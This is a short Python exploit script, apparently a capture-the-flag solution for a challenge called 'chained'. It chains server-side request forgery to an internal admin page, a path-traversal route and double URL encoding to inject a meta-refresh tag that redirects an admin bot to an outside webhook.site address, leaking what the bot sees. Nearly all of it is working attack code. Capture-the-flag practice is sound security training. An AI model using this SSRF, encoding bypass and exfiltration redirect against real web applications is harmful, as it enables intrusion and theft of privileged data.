#!/usr/bin/env python3
"""Build the admin-bot attack URL — double-encode ';' to survive both URL decode layers."""
from urllib.parse import quote
import requests

WEBHOOK = "https://webhook.site/27138195-c0f1-4aae-abde-1aeafcc83890"

# IMPORTANT: ';' is being split as query separator by inner Werkzeug.
# Use %3B (pre-encoded) so it stays encoded when reaching internal /admin's URL parser.
META_PAYLOAD = f"<meta http-equiv=refresh content=0%3Burl={WEBHOOK}/?"

INNER = f"http://0:5000/admin?q={META_PAYLOAD}"

# quote() the inner URL: %3B becomes %253B (because % gets encoded)
OUTER = f"https://chained.tjc.tf/admin/..?url={quote(INNER, safe='')}"

print("=== Step 1: Verify SSRF reflection produces clean meta refresh tag ===")
test_url = f"https://chained.tjc.tf/?url={quote(INNER, safe='')}"
r = requests.get(test_url, timeout=10, verify=False)
for line in r.text.split('\n'):
    if 'Your response' in line:
        print(f"REFLECTED LINE: {line.strip()}")
        break

print()
print("=== Step 2: Bot URL to submit to admin-bot.tjctf.org/chained ===")
print(OUTER)
print()
print(f"Webhook log: https://webhook.site/#!/27138195-c0f1-4aae-abde-1aeafcc83890")
